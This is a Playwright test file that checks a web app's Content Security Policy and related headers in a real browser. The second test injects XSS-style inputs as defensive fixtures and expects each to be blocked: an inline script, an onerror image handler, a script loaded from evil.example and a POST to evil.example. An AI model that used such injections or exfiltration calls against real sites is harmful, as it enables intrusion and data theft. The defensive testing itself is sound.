import { expect, test } from '@playwright/test';

/**
 * The web app's security headers (firebase.json), in a real browser: the policy lets the app run,
 * and stops what an injected script would try. The whole journey in onboarding.spec.ts runs under
 * the same headers and fails on any console error, so a policy too tight for the app shows there.
 */
test('the page can’t be framed, and says what it may use', async ({ request }) => {
  const headers = (await request.get('/')).headers();
  expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
  expect(headers['content-security-policy']).not.toMatch(/script-src[^;]*'unsafe-/);
  expect(headers['x-frame-options']).toBe('DENY');
  expect(headers['x-content-type-options']).toBe('nosniff');
  expect(headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
  // Google's sign-in window has to be able to answer the page that opened it.
  expect(headers['cross-origin-opener-policy']).toBe('same-origin-allow-popups');
});

test('injected code doesn’t run, and nothing can be sent elsewhere', async ({ page }) => {
  await page.goto('/');
  await expect(page.getByText('A hundred theories.')).toBeVisible();
  const outcome = await page.evaluate(async () => {
    const world = window as unknown as { ran: string[] };
    world.ran = [];
    const blocked: string[] = [];
    document.addEventListener('securitypolicyviolation', (event) =>
      blocked.push(event.effectiveDirective),
    );
    const inline = document.createElement('script');
    inline.textContent = "window.ran.push('inline')";
    document.body.append(inline);
    const holder = document.createElement('div');
    holder.innerHTML = '<img src="data:,x" onerror="window.ran.push(\'handler\')">';
    document.body.append(holder);
    const elsewhere = document.createElement('script');
    elsewhere.src = 'https://evil.example/x.js';
    document.body.append(elsewhere);
    const sent = await fetch('https://evil.example/', { method: 'POST', body: 'x' }).then(
      () => true,
      () => false,
    );
    const frame = document.createElement('iframe');
    frame.src = 'https://evil.example/';
    document.body.append(frame);
    await new Promise((resolve) => setTimeout(resolve, 500));
    return { ran: world.ran, sent, blocked: [...new Set(blocked)].sort() };
  });
  expect(outcome.ran).toEqual([]);
  expect(outcome.sent).toBe(false);
  expect(outcome.blocked).toEqual([
    'connect-src',
    'frame-src',
    'script-src-attr',
    'script-src-elem',
  ]);
});

test('the microphone’s processor loads from the app’s own address', async ({ page }) => {
  await page.goto('/');
  const made = await page.evaluate(async () => {
    const context = new AudioContext();
    await context.audioWorklet.addModule('/down-to-speech.js');
    const node = new AudioWorkletNode(context, 'down-to-speech', {
      numberOfOutputs: 0,
      processorOptions: { rate: 16_000 },
    });
    return node instanceof AudioWorkletNode;
  });
  expect(made).toBe(true);
});
